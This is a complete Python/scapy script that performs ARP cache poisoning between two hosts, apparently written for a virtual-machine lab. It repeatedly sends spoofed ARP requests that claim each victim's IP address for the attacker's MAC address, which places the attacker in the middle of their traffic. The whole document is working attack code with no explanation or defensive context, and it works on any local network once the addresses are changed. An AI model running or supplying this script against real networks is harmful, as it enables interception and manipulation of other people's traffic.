#!/usr/bin/python3 
from scapy.all import *
import time

def send_pkt(src_ip,dst_ip):

    BROADCAST_MAC = "ff:ff:ff:ff:ff:ff"
    VM01_MAC      = "00:50:56:95:5b:91" #attacker mac addr
    
    ether        = Ether()
    ether.dst    = BROADCAST_MAC
    ether.src    = VM01_MAC

    arp          = ARP()
    arp.psrc     = src_ip
    arp.hwsrc    = VM01_MAC
    arp.pdst     = dst_ip
    arp.hwdst    = BROADCAST_MAC
    arp.op       = 1     #send request
    frame        = ether/arp
    sendp(frame)


print("sending spoofed request to both nodes (VM's).......")

while True:
    print("impersonating VM03")
    send_pkt("172.16.0.2", "172.16.0.3")  #impesonating VM03

    print("impersonating VM02")
    send_pkt("172.16.0.3", "172.16.0.2")  #impersonating VM02
    time.sleep(3)                         #send continues request
